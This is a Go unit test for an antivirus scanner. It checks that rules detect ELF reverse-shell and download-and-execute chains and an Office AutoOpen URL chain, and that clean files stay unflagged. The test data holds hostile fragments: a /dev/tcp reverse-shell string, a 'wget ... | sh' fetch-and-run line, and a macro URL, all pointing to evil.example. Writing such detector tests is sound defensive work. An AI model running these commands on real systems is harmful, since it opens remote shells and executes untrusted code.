package av

import "testing"

func TestV6Wave2ELFOfficeDetectors(t *testing.T) {
	elf := append(v2TestELF(), []byte("/dev/tcp/1.2.3.4/4444 wget http://evil.example/x -O - | sh")...)
	r := avScanBytes(t, "v6mod.elf", elf, nil)
	for _, rule := range []string{"ELF_REVERSE_SHELL_CHAIN", "ELF_DOWNLOAD_EXEC_CHAIN"} {
		if !hasFinding(r, rule, "v6mod.elf", "") {
			t.Fatalf("missing %s: %+v", rule, r.Findings)
		}
	}
	doc := []byte("AutoOpen http://evil.example/a.exe")
	r = avScanBytes(t, "v6doc.docm", doc, nil)
	if !hasFinding(r, "OFFICE_URL_AUTOEXEC_CHAIN", "v6doc.docm", "") {
		t.Fatalf("missing office chain: %+v", r.Findings)
	}
	rules := []string{"ELF_REVERSE_SHELL_CHAIN", "ELF_DOWNLOAD_EXEC_CHAIN", "OFFICE_URL_AUTOEXEC_CHAIN"}
	for _, tc := range []struct {
		name string
		data []byte
	}{{"clean.txt", []byte("just some clean notes")}, {"clean.elf", v2TestELF()}} {
		r := avScanBytes(t, tc.name, tc.data, nil)
		for _, rule := range rules {
			if hasFinding(r, rule, tc.name, "") {
				t.Fatalf("false positive %s on %s", rule, tc.name)
			}
		}
	}
}
